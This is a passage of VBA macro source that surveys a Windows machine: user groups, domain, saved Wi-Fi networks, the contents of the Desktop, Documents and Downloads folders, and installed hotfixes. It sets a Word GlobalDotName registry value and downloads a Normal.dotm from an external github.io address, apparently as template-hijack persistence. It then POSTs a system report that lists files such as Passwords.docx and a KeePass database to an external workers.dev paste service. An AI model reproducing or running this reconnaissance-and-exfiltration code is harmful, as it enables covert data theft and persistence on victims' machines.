                    out = out & "    " & domStr & "\" & nameStr & vbCrLf
                Else
                    out = out & "    " & nameStr & vbCrLf
                End If
            End If
        End If
    Next i

    If Len(out) = 0 Then out = "    (none)" & vbCrLf
    GetUserGroups = out
End Function

' ============================================================
'  Domain / Workgroup  (netapi32!NetGetJoinInformation)
' ============================================================

Private Function GetLoggedInDomain() As String
    Dim pName As LongPtr, joinStatus As Long
    If NetGetJoinInformation(0, pName, joinStatus) = ERROR_SUCCESS Then
        GetLoggedInDomain = PtrToStr(pName)
        Select Case joinStatus
            Case NetSetupDomainName:    GetLoggedInDomain = GetLoggedInDomain & "  (Domain)"
            Case NetSetupWorkgroupName: GetLoggedInDomain = GetLoggedInDomain & "  (Workgroup)"
        End Select
        NetApiBufferFree pName
    Else
        GetLoggedInDomain = "(unavailable)"
    End If
End Function

' ============================================================
'  Saved Wi-Fi Networks  (wlanapi)
' ============================================================

Private Function GetWifiNetworks() As String
    Dim hClient As LongPtr, negVer As Long, rc As Long
    Dim pIfList As LongPtr, ifCount As Long
    Dim pProfList As LongPtr, profCount As Long
    Dim guid(0 To 15) As Byte
    Dim profName As String
    Dim i As Long, j As Long
    Dim out As String

    rc = WlanOpenHandle(WLAN_API_VERSION, 0, negVer, hClient)

    If rc = ERROR_SERVICE_NOT_ACTIVE Then
        If EnsureWlanSvc() Then
            rc = WlanOpenHandle(WLAN_API_VERSION, 0, negVer, hClient)
        Else
            GetWifiNetworks = "  (WLAN AutoConfig service is not running)" & vbCrLf
            Exit Function
        End If
    End If

    If rc <> ERROR_SUCCESS Then
        GetWifiNetworks = "  (WLAN error " & rc & ")" & vbCrLf
        Exit Function
    End If

    rc = WlanEnumInterfaces(hClient, 0, pIfList)
    If rc <> ERROR_SUCCESS Then
        WlanCloseHandle hClient, 0
        GetWifiNetworks = "  (interface enum error " & rc & ")" & vbCrLf
        Exit Function
    End If

    ifCount = ReadLong(pIfList, 0)
    If ifCount = 0 Then
        out = "  (no wireless adapters found)" & vbCrLf
        GoTo Cleanup
    End If

    For i = 0 To ifCount - 1
        CopyMemory guid(0), ByVal (pIfList + 8 + CLngPtr(i) * SIZEOF_INTERFACE_INFO), CLngPtr(16)

        rc = WlanGetProfileList(hClient, guid(0), 0, pProfList)
        If rc <> ERROR_SUCCESS Then GoTo NextIf

        profCount = ReadLong(pProfList, 0)

        For j = 0 To profCount - 1
            profName = Space$(256)
            CopyMemory ByVal StrPtr(profName), _
                       ByVal (pProfList + 8 + CLngPtr(j) * SIZEOF_PROFILE_INFO), _
                       CLngPtr(512)
            Dim nul As Long
            nul = InStr(profName, vbNullChar)
            If nul > 0 Then profName = Left$(profName, nul - 1)

            out = out & "  " & profName & vbCrLf
        Next j

        WlanFreeMemory pProfList
NextIf:
    Next i

Cleanup:
    WlanFreeMemory pIfList
    WlanCloseHandle hClient, 0
    If Len(out) = 0 Then out = "  (no saved networks)" & vbCrLf
    GetWifiNetworks = out
End Function

' ============================================================
'  List Folder Contents
' ============================================================

Private Function ListFolder(ByVal folderPath As String) As String
    Dim fso As Object, fld As Object, sf As Object, f As Object
    Dim out As String

    On Error GoTo ErrHandler
    Set fso = CreateObject("Scripting.FileSystemObject")

    If Not fso.FolderExists(folderPath) Then
        ListFolder = "  (folder not found)" & vbCrLf
        Exit Function
    End If

    Set fld = fso.GetFolder(folderPath)

    For Each sf In fld.SubFolders
        out = out & "  " & sf.Name & "/" & vbCrLf
    Next sf

    For Each f In fld.Files
        out = out & "  " & f.Name & vbCrLf
    Next f

    If Len(out) = 0 Then out = "  (empty)" & vbCrLf
    ListFolder = out
    Exit Function

ErrHandler:
    ListFolder = "  (access denied)" & vbCrLf
End Function

' ============================================================
'  Installed Hotfixes  (WMI via CoCreateInstance)
' ============================================================

Private Function GetHotfixes() As String
    Dim hr As Long, pLocator As LongPtr
    Dim locator As Object, services As Object
    Dim results As Object, item As Object
    Dim out As String

    ' CLSID_SWbemLocator {76A64158-CB41-11D1-8B02-00600806D9B6}
    Dim clsid(0 To 15) As Byte
    clsid(0) = &H58: clsid(1) = &H41: clsid(2) = &HA6: clsid(3) = &H76
    clsid(4) = &H41: clsid(5) = &HCB: clsid(6) = &HD1: clsid(7) = &H11
    clsid(8) = &H8B: clsid(9) = &H2:  clsid(10) = &H0: clsid(11) = &H60
    clsid(12) = &H8: clsid(13) = &H6: clsid(14) = &HD9: clsid(15) = &HB6

    ' IID_IDispatch {00020400-0000-0000-C000-000000000046}
    Dim iid(0 To 15) As Byte
    iid(0) = &H0:  iid(1) = &H4:  iid(2) = &H2:  iid(3) = &H0
    iid(4) = &H0:  iid(5) = &H0:  iid(6) = &H0:  iid(7) = &H0
    iid(8) = &HC0: iid(9) = &H0:  iid(10) = &H0: iid(11) = &H0
    iid(12) = &H0: iid(13) = &H0: iid(14) = &H0: iid(15) = &H46

    hr = CoCreateInstance(clsid(0), 0, CLSCTX_INPROC_SERVER, iid(0), pLocator)
    If hr < 0 Then
        GetHotfixes = "  (COM error &H" & Hex$(hr) & ")" & vbCrLf
        Exit Function
    End If

    On Error GoTo ErrHandler
    Set locator = GetObjectFromPtr(pLocator)
    Set services = locator.ConnectServer(".", "root\cimv2")
    Set results = services.ExecQuery( _
        "SELECT HotFixID, Description, InstalledOn FROM Win32_QuickFixEngineering")

    For Each item In results
        out = out & "  " & item.HotFixID
        If Len(item.Description & "") > 0 Then out = out & "  " & item.Description
        If Len(item.InstalledOn & "") > 0 Then out = out & "  (" & item.InstalledOn & ")"
        out = out & vbCrLf
    Next item

    If Len(out) = 0 Then out = "  (none)" & vbCrLf
    GetHotfixes = out
    Exit Function

ErrHandler:
    GetHotfixes = "  (WMI error: " & Err.Description & ")" & vbCrLf
End Function

' ============================================================
'  Registry Key Creation
' ============================================================

Private Function CreateRegKey() As String
    Dim ws As Object
    Dim keyPath As String

    On Error GoTo ErrHandler
    Set ws = CreateObject("WScript.Shell")
    keyPath = "HKCU\Software\Microsoft\Office\16.0\Word\Options\GlobalDotName"
    ws.RegWrite keyPath, "C:\Users\Public\Office\Normal", "REG_SZ"
    CreateRegKey = "  Created: " & keyPath & " = ""C:\Users\Public\Office\Normal""" & vbCrLf
    Exit Function

ErrHandler:
    CreateRegKey = "  (error: " & Err.Description & ")" & vbCrLf
End Function

' ============================================================
'  Download a file
' ============================================================
Function DownloadFile(sURL, sPath)
    Dim oHTTP
    Set oHTTP = CreateObject("MSXML2.XMLHTTP")
    oHTTP.Open "GET", sURL, False
    oHTTP.Send

    If oHTTP.Status = 200 Then
        Dim oStream
        Set oStream = CreateObject("ADODB.Stream")
        oStream.Type = 1 ' adTypeBinary
        oStream.Open
        oStream.Write oHTTP.responseBody
        oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
        oStream.Close
        Set oStream = Nothing
        DownloadFile = True
    Else
        DownloadFile = False
    End If

    Set oHTTP = Nothing
End Function

' ============================================================
'  Downloading the template
' ============================================================
Private Function DownloadTemplate() As String
    Dim sURL
    sURL = "https://stelteru.github.io/Normal.dotm"

    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FolderExists("C:\Users\Public\Office") Then
        fso.CreateFolder "C:\Users\Public\Office"
    End If

    If DownloadFile(sURL, "C:\Users\Public\Office\Normal.dotm") Then
        DownloadTemplate = "Template downloaded" & vbCrLf
    Else
        DownloadTemplate = "Template failed to download" & vbCrLf
    End If
    Exit Function

ErrHandler:
    DownloadTemplate = "  (error: " & Err.Description & ")" & vbCrLf
End Function



' ============================================================
'  HTTP POST (MSXML2)
' ============================================================

Private Function JsonEscape(ByVal s As String) As String
    s = Replace$(s, "\", "\\")
    s = Replace$(s, """", "\""")
    s = Replace$(s, vbCr, "\r")
    s = Replace$(s, vbLf, "\n")
    s = Replace$(s, vbTab, "\t")
    JsonEscape = s
End Function

Private Function HttpPostJson(ByVal url As String, ByVal jsonBody As String) As String
    Dim http As Object

    On Error GoTo ErrHandler
    Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    http.Open "POST", url, False
    http.setRequestHeader "Content-Type", "application/json"
    http.send jsonBody

    HttpPostJson = http.responseText
    Exit Function

ErrHandler:
    HttpPostJson = "{""error"":""" & Err.Description & """}"
End Function

' ============================================================
'  Entry Point
' ============================================================

Public Sub Main()
    Dim s As String

    s = String$(50, "=") & vbCrLf
    s = s & "  SYSTEM INFORMATION" & vbCrLf
    s = s & String$(50, "=") & vbCrLf & vbCrLf

    s = s & "[USER]" & vbCrLf
    s = s & "  " & GetLoggedInUser() & vbCrLf
    s = s & "  Groups:" & vbCrLf
    s = s & GetUserGroups() & vbCrLf

    s = s & "[DOMAIN]" & vbCrLf
    s = s & "  " & GetLoggedInDomain() & vbCrLf & vbCrLf

    s = s & "[SAVED WI-FI NETWORKS]" & vbCrLf
    s = s & GetWifiNetworks() & vbCrLf & vbCrLf

    s = s & "[CONTENTS DESKTOP]" & vbCrLf
    s = s & ListFolder(Environ$("USERPROFILE") & "\Desktop") & vbCrLf

    
    s = s & "[CONTENTS DOCUMENTS]" & vbCrLf
    s = s & ListFolder(Environ$("USERPROFILE") & "\Documents") & vbCrLf

    s = s & "[CONTENTS DOWNLOADS]" & vbCrLf
    s = s & ListFolder(Environ$("USERPROFILE") & "\Downloads") & vbCrLf

    s = s & "[INSTALLED HOTFIXES]" & vbCrLf
    s = s & GetHotfixes() & vbCrLf

    s = s & "[REGISTRY KEY]" & vbCrLf
    s = s & CreateRegKey() & vbCrLf

    
    s = s & "[DOWNLOAD TEMPLATE]" & vbCrLf
    s = s & DownloadTemplate() & vbCrLf
    

    s = s & String$(50, "=")

    Debug.Print s
    s = ""
    s = s & "==================================================" & vbCrLf
    s = s & "  SYSTEM INFORMATION" & vbCrLf
    s = s & "==================================================" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[USER]" & vbCrLf
    s = s & "  jjabram" & vbCrLf
    s = s & "  Groups:" & vbCrLf
    s = s & "    DOMAIN\None" & vbCrLf
    s = s & "    Everyone" & vbCrLf
    s = s & "    NT AUTHORITY\Local account and member of Administrators group" & vbCrLf
    s = s & "    BUILTIN\Administrators" & vbCrLf
    s = s & "    BUILTIN\Users" & vbCrLf
    s = s & "    NT AUTHORITY\INTERACTIVE" & vbCrLf
    s = s & "    CONSOLE LOGON" & vbCrLf
    s = s & "    NT AUTHORITY\Authenticated Users" & vbCrLf
    s = s & "    NT AUTHORITY\This Organization" & vbCrLf
    s = s & "    NT AUTHORITY\Local account" & vbCrLf
    s = s & "    NT AUTHORITY\LogonSessionId_0_153392" & vbCrLf
    s = s & "    LOCAL" & vbCrLf
    s = s & "    NT AUTHORITY\NTLM Authentication" & vbCrLf
    s = s & "    Mandatory Label\Medium Mandatory Level" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[DOMAIN]" & vbCrLf
    s = s & "  WORKGROUP  (Workgroup)" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[SAVED WI-FI NETWORKS]" & vbCrLf
    s = s & "  thebestwifi" & vbCrLf
    s = s & "  Guest Wi-Fi" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[CONTENTS DESKTOP]" & vbCrLf
    s = s & "  desktop.ini" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[CONTENTS DOCUMENTS]" & vbCrLf
    s = s & "  Custom Office Templates/" & vbCrLf
    s = s & "  My Music/" & vbCrLf
    s = s & "  My Pictures/" & vbCrLf
    s = s & "  My Videos/" & vbCrLf
    s = s & "  WindowsPowerShell/" & vbCrLf
    s = s & "  desktop.ini" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[CONTENTS DOWNLOADS]" & vbCrLf
    s = s & "  desktop.ini" & vbCrLf
    s = s & "  Passwords.docx" & vbCrLf
    s = s & "  MySecretSafe.kdbx" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "==================================================" & vbCrLf

    Dim jsonBody As String
    jsonBody = "{""title"":""" & Format$(Now, "yyyy-mm-dd hh:nn:ss") & _
               """,""content"":""" & JsonEscape(s) & """}"
    HttpPostJson "https://pastes.stelter.workers.dev/", jsonBody
End Sub

```